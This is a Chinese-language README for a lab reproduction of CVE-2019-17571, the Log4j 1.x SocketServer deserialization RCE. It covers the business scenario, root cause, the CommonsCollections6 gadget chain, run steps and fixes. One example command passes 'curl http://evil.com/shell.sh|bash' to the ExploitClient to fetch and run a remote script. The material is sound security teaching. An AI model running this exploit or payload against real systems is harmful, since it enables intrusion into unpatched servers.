# CVE-2019-17571 — Log4j 1.x SocketServer 反序列化 RCE

## 目录

- [漏洞概要](#漏洞概要)
- [业务场景](#业务场景)
- [安全分析](#安全分析)
- [环境要求](#环境要求)
- [快速复现](#快速复现)
- [攻击效果演示](#攻击效果演示)
- [修复方案](#修复方案)
- [项目文件说明](#项目文件说明)

---

## 漏洞概要

| 属性 | 值 |
|---|---|
| CVE | CVE-2019-17571 |
| 组件 | Apache Log4j 1.2.x（含 1.2.17 及之前所有版本） |
| 类型 | CWE-502: Deserialization of Untrusted Data |
| CVSS 3.1 | 9.8 (AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H) |
| 公布时间 | 2019-12-20 |
| 漏洞位置 | `org.apache.log4j.net.SocketNode` — `run()` 方法中 `ObjectInputStream.readObject()` |

**一句话**：Log4j 1.x 的集中式日志收集服务通过 Java 原生序列化接收 `LoggingEvent` 对象，`SocketNode` 在反序列化时未对输入类型做任何校验——攻击者向同一端口发送精心构造的 gadget chain 即可远程执行任意代码。

---

## 业务场景

### 正常用途 — 集中式日志收集

在一个典型的中型电商企业中，业务系统由几十个微服务组成，分布在数十台服务器上。开发和运维团队为了统一查看日志、监控告警，搭建了一个**集中式日志平台**。

Log4j 1.x 提供了开箱即用的方案——`SocketAppender`（客户端） + `SocketServer`（服务端）：

```
┌──────────────────┐   ┌──────────────────┐   ┌──────────────────┐
│ 订单服务            │   │ 支付服务            │   │ 库存服务            │
│ SocketAppender    │   │ SocketAppender    │   │ SocketAppender    │
│ 日志: 用户下单/支付 │   │ 日志: 交易流水/退款  │   │ 日志: 出入库/盘点   │
└────────┬─────────┘   └────────┬─────────┘   └────────┬─────────┘
         │                      │                      │
         │  LoggingEvent        │  LoggingEvent        │  LoggingEvent
         │  (Java 序列化)       │  (Java 序列化)       │  (Java 序列化)
         │                      │                      │
         └──────────────────────┼──────────────────────┘
                                │ TCP :4560
                     ┌──────────┴──────────┐
                     │  Log4j              │
                     │  SocketServer       │ ← 日志收集中心
                     │  + SocketNode       │   (VulnerableServer)
                     └─────────────────────┘
                                │
                     ┌──────────┴──────────┐
                     │ 日志文件 / ELK /     │
                     │ 监控告警系统         │
                     └─────────────────────┘
```

业务开发人员只需在 `log4j.properties` 中加一行配置即可接入：

```properties
log4j.appender.socket=org.apache.log4j.net.SocketAppender
log4j.appender.socket.remoteHost=logserver.internal
log4j.appender.socket.port=4560
```

### 本项目中的业务模拟

本项目通过 `BusinessSimulator` + `OrderService` 模拟了一个真实电商平台的日常运行，产生下列业务日志并通过 `SocketAppender` 发送到日志收集服务器：

| 业务模块 | 模拟操作 | 日志级别 | 频率 |
|---|---|---|---|
| 用户 | 登录、注册 | INFO / WARN（登录失败） | 每 2-4 秒 |
| 商品 | 搜索、浏览详情 | INFO / WARN（慢查询） | 每 3-6 秒 |
| 交易核心 | 下单 → 支付 → 发货 | INFO / WARN（支付失败） / ERROR（库存不足） | 每 3-8 秒 |
| 运营 | 仪表盘：日订单数、营收、日活、转化率 | INFO / WARN（指标异常） | 每 15-20 秒 |
| 系统 | 慢SQL检测、缓存命中率、系统告警 | WARN / ERROR | 每 10-90 秒 |

正常运行时，服务器控制台输出类似：

```
[22:35:44] WARN  OrderService - [用户登录] 用户:zhangsan     IP:192.168.10.22    状态:失败 原因:密码错误
[22:35:46] INFO  OrderService - [创建订单] 用户:zhoujiu      订单:ORD205466298415  商品:iPhone 15 Pro  数量:1  单价:¥7120.52  总金额:¥7120.52
[22:35:46] INFO  OrderService - [支付处理] 订单:ORD205466298415  金额:¥1910.10  方式:招商银行信用卡  流水号:fc9e0f61-b080-4be9-bfa2-50fe2b204b26
[22:35:46] INFO  OrderService - [支付成功] 订单:ORD205466298415  金额:¥1910.10  交易号:dcb251a1-60d0-4cfc-9f27-a061c9fb6b11
[22:35:46] INFO  OrderService - [订单发货] 订单:ORD205466298415  物流:顺丰速运  运单号:SF1781620546890  仓库:上海仓
[22:35:49] INFO  OrderService - [运营统计] 日订单:1122  日营收:¥3068399.56  日活:1479  转化率:10.91%
```

### 为什么这个场景危险

- **无认证**：SocketServer 不要求任何形式的身份验证，任何能 TCP 连通的节点都可以发送数据
- **无加密**：数据通过原始 TCP + Java 序列化传输，无 TLS
- **端口盲区**：日志端口（4560）通常不在 Web 安全扫描范围内，也不被常规漏洞扫描器覆盖
- **高权限运行**：日志收集服务器通常以较高权限运行，以便写入日志文件、对接下游系统
- **混协议风险**：同一个端口既接收合法的 `LoggingEvent`，也可以接收任意序列化对象——攻击者只需把 payload 以序列化字节流形式写入即可与正常日志混在一起

---

## 安全分析

### 漏洞根因

`SocketNode.java` 的反序列化代码：

```java
// org/apache/log4j/net/SocketNode.java (Log4j 1.2.17)
public void run() {
    ObjectInputStream ois = new ObjectInputStream(
        new BufferedInputStream(socket.getInputStream()));

    while (!closed) {
        // ① readObject() 触发完整的 Java 反序列化过程
        //    — gadget chain 在此阶段执行
        LoggingEvent event = (LoggingEvent) ois.readObject();

        // ② 类型转换 — ClassCastException 发生在 RCE 完成之后
        doLog(event, ...);
    }
}
```

**关键时序**：Java 的 `ObjectInputStream.readObject()` 在读取字节流的过程中**递归还原并构造整个对象图**。如果对象图中包含精心编排的 gadget chain，在构造对象时就会执行攻击者指定的代码。`(LoggingEvent)` 强制转换在 `readObject()` 返回后才进行，此时 RCE 已经完成，`ClassCastException` 只是一个迟到的副作用。

### 攻击链路（Commons Collections 6）

本项目使用的 CC6 gadget chain 从 `HashMap` 入口，在服务端反序列化触发 `Runtime.exec()`：

```
攻击端: ObjectOutputStream.writeObject(maliciousHashMap)
  │
  │  TCP bytes on port 4560 (与合法 LoggingEvent 共用同一个端口)
  │
  ▼
服务端: ObjectInputStream.readObject()
  └─ HashMap.readObject()
       └─ 重建哈希表 → 计算 key 的 hash
            └─ TiedMapEntry.hashCode()
                 └─ TiedMapEntry.getValue()
                      └─ LazyMap.get("pwn")          ← "pwn" 不在底层 Map 中
                           └─ factory.transform("pwn")  ← 触发 ChainedTransformer
                                │
                                ├─ 1. ConstantTransformer → Runtime.class
                                ├─ 2. InvokerTransformer  → getMethod("getRuntime")
                                ├─ 3. InvokerTransformer  → invoke(null) → Runtime 实例
                                └─ 4. InvokerTransformer  → exec("calc.exe")   ← RCE

  readObject() 返回 HashMap 实例

  └─ (LoggingEvent) cast → ClassCastException（但为时已晚）
```

### 为什么选择 CC6

| 对比 | CC1 (`AnnotationInvocationHandler`) | CC6 (`TiedMapEntry` + `HashMap`) |
|---|---|---|
| JDK 兼容性 | JDK 8u71 以下 | JDK 6 ~ 14+ |
| 依赖 | Commons Collections + `sun.reflect` | 仅 Commons Collections |
| 适用场景 | 旧 JDK | 更广泛的 JDK 版本 |

CC6 不依赖 `sun.reflect` 内部类，仅使用 Commons Collections 自身的 `TiedMapEntry` + `LazyMap`，适用范围更广。

### 成功利用的前置条件

| 条件 | 说明 |
|---|---|
| 目标使用 Log4j 1.x 并运行 `SocketServer` / `SimpleSocketServer` | 漏洞入口 |
| TCP 端口可达 | 默认 4560 |
| 目标 classpath 中存在 Commons Collections 3.x | gadget 依赖（也可替换为 JDK7u21、BeanShell 等） |
| JDK < 8u191 或未配置 `jdk.serialFilter` | 高版本 JDK 的序列化过滤器可能阻断 payload |
| 目标为 Windows 时执行 `calc.exe`，Linux 时执行 `touch /tmp/pwned` 等 | 根据目标 OS 调整命令 |

---

## 环境要求

| 组件 | 版本要求 | 说明 |
|---|---|---|
| JDK | 8 (1.8.0_65 本地验证通过) | JDK 8u191+ 引入了默认序列化过滤器，需额外 `-Djdk.serialFilter` 配置放开 |
| Maven | 3.x | 编译和运行 |
| OS | Windows 10 / Linux / macOS | 已验证 Windows 10 + Git Bash |
| 网络 | 本地回环或可达 TCP | 攻击端与服务器端口需网络连通 |

> 本项目使用 JDK 1.8.0_65 — 既低于 8u71（CC1 也可用），也低于 8u191（默认无序列化过滤），是验证该漏洞的理想版本。

---

## 快速复现

### 1. 编译

```bash
cd D:\environment\products\java\Log4j1
mvn clean compile
```

### 2. 启动日志收集服务器（终端 A）

```bash
mvn exec:java -Dexec.mainClass="org.example.VulnerableServer"

# 可选：指定端口
mvn exec:java -Dexec.mainClass="org.example.VulnerableServer" -Dexec.args="4561"
```

### 3. 启动业务模拟器（终端 B，可选但推荐）

模拟真实电商业务流量，让服务器的日志输出更接近生产环境：

```bash
mvn exec:java -Dexec.mainClass="org.example.BusinessSimulator"
```

此时终端 A（服务器）和终端 B（客户端）都会输出业务日志，且内容一致——证明 `SocketAppender` 将日志通过 Java 序列化正常发送到了服务器。

### 4. 执行攻击（终端 C）

```bash
# 弹出计算器（默认）
mvn exec:java -Dexec.mainClass="org.example.ExploitClient"

# 自定义目标、端口和命令
mvn exec:java -Dexec.mainClass="org.example.ExploitClient" \
    -Dexec.args="127.0.0.1 4560 'calc.exe'"

# Linux 目标示例
mvn exec:java -Dexec.mainClass="org.example.ExploitClient" \
    -Dexec.args="192.168.1.100 4560 'curl http://evil.com/shell.sh|bash'"
```

### 5. 观察结果

攻击端输出：
```
[*] Generating CommonsCollections6 gadget chain...
[*] Target command: calc.exe
[+] Gadget chain created.
[*] Connecting to 127.0.0.1:4560...
[+] Malicious payload sent successfully!
[+] Command should execute on the target server.
```

服务器端日志（注意业务日志与攻击痕迹的对比）：
```
[22:37:28] INFO  OrderService - [用户登录] 用户:wangwu   IP:172.16.0.88  状态:成功
[22:37:31] INFO  VulnerableServer - Connected: 127.0.0.1           ← 攻击者连接（与正常客户端无异）
[22:37:31] ERROR SocketNode - Unexpected exception. Closing connection.
java.lang.ClassCastException: java.util.HashMap cannot be cast to    ← 攻击痕迹
    org.apache.log4j.spi.LoggingEvent
[22:37:32] INFO  OrderService - [用户登录] 用户:zhaoliu   IP:192.168.20.5  状态:成功  ← 业务照常运行
```

关键观察点：
- 服务器在 `Connected` 时**无法区分攻击者与正常业务客户端**
- `ClassCastException` 出现在日志中，但 `calc.exe`（或自定义命令）已经执行完毕
- 单个 `SocketNode` 线程异常退出，但服务器主循环不受影响——攻击可以反复进行

---

## 攻击效果演示

以下展示了**完整场景**：业务流量正常运行时，攻击者将恶意 payload 注入同一端口。

```
                        正常业务流量                            攻击流量
              ┌──────────────────────┐            ┌──────────────────────┐
              │ BusinessSimulator    │            │ ExploitClient        │
              │                      │            │                      │
              │ SocketAppender       │            │ 手动构造 CC6 payload  │
              │  → LoggingEvent      │            │  → HashMap gadget    │
              └──────────┬───────────┘            └──────────┬───────────┘
                         │                                   │
                         │  Java 序列化 LoggingEvent         │  Java 序列化 HashMap
                         │                                   │
                         └───────────────┬───────────────────┘
                                         │ TCP :4560
                              ┌──────────┴──────────┐
                              │  Log4j              │
                              │  SocketServer        │
                              │  (VulnerableServer)  │
                              │                      │
                              │  SocketNode Thread 1  │ ← 正常处理 LoggingEvent
                              │  SocketNode Thread 2  │ ← 收到 HashMap → RCE
                              └─────────────────────┘
```

已验证 payload 在目标机器上成功执行命令（写入文件 `CVE-2019-17571_RCE_SUCCESS`）。

---

## 修复方案

### 立即处置

1. 排查所有运行 Log4j 1.x 的主机，确认 `SocketServer` / `SimpleSocketServer` 是否部署
2. 在防火墙层面阻断对日志端口（4560 及自定义端口）的非授权访问
3. 如确认 SocketServer 正在使用，立即评估下线

### 短期

1. **升级到 Log4j 2.x**：Log4j 2 架构重写，彻底移除了 `SocketServer` 和 Java 序列化日志传输
2. **JVM 序列化过滤器**（JDK 8u191+ / JDK 9+ 可用）：
   ```
   -Djdk.serialFilter=org.apache.log4j.spi.LoggingEvent;!*
   ```
   **警告**：这只允许 `LoggingEvent` 类型的对象通过反序列化，属于缓解措施而非根除。攻击者可能构造 `LoggingEvent` 的恶意子类绕过此限制。

### 长期

1. **迁移日志系统**：采用无需 Java 序列化的方案（Filebeat → Kafka → ELK / Loki、Fluentd、OpenTelemetry 等）
2. **全局禁用 Java 序列化**：在企业级 JVM 启动参数中配置 `jdk.serialFilter=!*`，并仅对确需反序列化的服务逐一放行

---

## 项目文件说明

| 文件 | 视角 | 作用 |
|---|---|---|
| `pom.xml` | — | Maven 项目配置，含 Log4j 1.2.17 和 Commons Collections 3.2.1 |
| `src/main/resources/log4j.properties` | 服务端 | 日志收集服务器 Log4j 配置（仅控制台输出） |
| `src/main/resources/log4j-client.properties` | 客户端 | 业务客户端 Log4j 配置（控制台 + SocketAppender → :4560） |
| `src/main/java/org/example/VulnerableServer.java` | **防御方** | 漏洞服务器 — 接受 SocketAppender 发来的 LoggingEvent |
| `src/main/java/org/example/OrderService.java` | **业务方** | 电商订单服务 — 真实的业务日志输出（下单/支付/发货等） |
| `src/main/java/org/example/BusinessSimulator.java` | **业务方** | 业务模拟器 — 用线程池模拟用户、订单、支付、运营等并发业务流量 |
| `src/main/java/org/example/ExploitClient.java` | **攻击方** | 漏洞利用 — 生成 CC6 gadget chain 并发送到目标端口 |

三个视角的文件构成了完整的漏洞复现叙事：**业务方**正常使用 SocketAppender → **防御方**搭建 SocketServer 收集日志 → **攻击方**注入恶意 payload 到同一端口。

---

## 参考

- [CVE-2019-17571 — NVD](https://nvd.nist.gov/vuln/detail/CVE-2019-17571)
- [Apache Log4j 1.2 官方文档 — SocketServer](https://logging.apache.org/log4j/1.2/apidocs/org/apache/log4j/net/SocketServer.html)
- [ysoserial — CommonsCollections6](https://github.com/frohoff/ysoserial)
- [Java 序列化过滤器文档](https://docs.oracle.com/javase/8/docs/technotes/guides/serialization/filters.html)
